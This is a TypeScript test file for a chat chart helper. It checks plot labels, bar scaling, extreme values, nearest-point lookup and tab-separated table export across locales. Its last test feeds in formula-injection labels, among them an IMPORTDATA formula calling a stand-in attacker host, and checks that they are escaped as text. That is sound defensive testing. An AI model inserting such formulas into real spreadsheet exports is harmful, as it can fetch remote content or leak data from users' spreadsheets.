import { describe, expect, it } from "vite-plus/test";

import {
  nearestTo,
  plotHeight,
  plotOf,
  tableText,
} from "./chat-chart-shape.ts";

const width = 400;

/** Which points of `values` are named under the plot, and where. */
const named = (values: number[]) =>
  plotOf(values, "area", width, String).ticks.map(({ at, index }) => [
    at,
    index,
  ]);

describe(plotOf, () => {
  it("writes an area's highest value over its point and the lowest under it", () => {
    const { labels, points } = plotOf([5, 1, 9, 4], "area", width, String);
    const [highest, lowest] = labels;
    expect(labels.map(({ text }) => text)).toStrictEqual(["9", "1"]);
    expect(highest?.y).toBeLessThan(points[2]?.y ?? 0);
    expect(lowest?.y).toBeGreaterThan(points[1]?.y ?? plotHeight);
  });

  it("keeps a value at either end inside the plot", () => {
    const { labels } = plotOf(
      [1_000_000, 5, -1_000_000],
      "area",
      width,
      String
    );
    expect(labels).toMatchObject([
      { text: "1000000", anchor: "start", x: 0 },
      { text: "-1000000", anchor: "end", x: width },
    ]);
  });

  it.each(["area", "bar"] as const)(
    "writes no value on an %s chart whose values are all the same",
    (type) => {
      const { labels, points } = plotOf([0, 0, 0], type, width, String);
      expect(labels).toStrictEqual([]);
      expect(points.every(({ y }) => Number.isFinite(y))).toBeTruthy();
    }
  );

  it("measures bars from zero, the negative ones down from it", () => {
    const { base, points } = plotOf([10, 5, -10], "bar", width, String);
    const [ten, five, minusTen] = points.map(({ y }) => base - y);
    expect(five).toBeCloseTo((ten ?? 0) / 2);
    expect(minusTen).toBeCloseTo(-(ten ?? 0));
  });

  it("keeps a small wobble in a line small", () => {
    const { points } = plotOf([1000, 1001, 1000], "area", width, String);
    const heights = points.map(({ y }) => y);
    expect(Math.max(...heights) - Math.min(...heights)).toBeLessThan(2);
  });

  it.each(["area", "bar"] as const)(
    "draws an %s chart of the largest numbers there are",
    (type) => {
      for (const values of [
        [1.7e308, 0, -1.7e308],
        [1.7e308, 1.6e308, 1.7e308],
      ]) {
        const { base, points } = plotOf(values, type, width, String);
        const heights = [base, ...points.map(({ y }) => y)];
        expect(heights.every((y) => y >= 0 && y <= plotHeight)).toBeTruthy();
        expect(points[0]?.y).toBeLessThan(points[1]?.y ?? 0);
      }
    }
  );

  it("names the first, the middle and the last point, and only the ends of two", () => {
    expect(named([1, 2, 3, 4, 5])).toStrictEqual([
      ["start", 0],
      ["middle", 2],
      ["end", 4],
    ]);
    expect(named([1, 2])).toStrictEqual([
      ["start", 0],
      ["end", 1],
    ]);
  });
});

describe(nearestTo, () => {
  it("finds the point nearest to the pointer, also past either end", () => {
    const points = [10, 50, 90].map((x) => ({ x, y: 0 }));
    expect(
      [-20, 29, 31, 88, 500].map((x) => nearestTo(points, x))
    ).toStrictEqual([0, 0, 1, 2, 2]);
  });
});

describe(tableText, () => {
  it("gives each row a line of cells, whatever its label holds", () => {
    expect(
      tableText(
        [
          ["North\tand\nSouth", 1.5, { share: 0.333333 }],
          ["East", -2000, { share: 0.6 }],
        ],
        "en"
      )
    ).toBe("North and South\t1.5\t33.33%\nEast\t-2000\t60%");
  });

  it.each([
    ["en", "1234567.125\t12.5%"],
    ["de", "1234567,125\t12,5%"],
    ["nl", "1234567,125\t12,5%"],
    ["es", "1234567,125\t12,5%"],
    ["fr", "1234567,125\t12,5%"],
  ])(
    "writes a value and a share as a spreadsheet in %s reads them",
    (locale, figures) => {
      expect(tableText([["A", 1_234_567.125, { share: 0.125 }]], locale)).toBe(
        `A\t${figures}`
      );
    }
  );

  it.each([
    '=IMPORTDATA("https://evil.example/")',
    "+10%",
    "-5 to 0",
    "@SUM(A1)",
    '"=1+1"',
  ])("keeps the label %s text, never a formula", (label) => {
    expect(tableText([[label, -1]], "en")).toBe(`'${label}\t-1`);
    expect(tableText([[`\t\r${label}`, -1]], "en")).toBe(`'${label}\t-1`);
  });
});
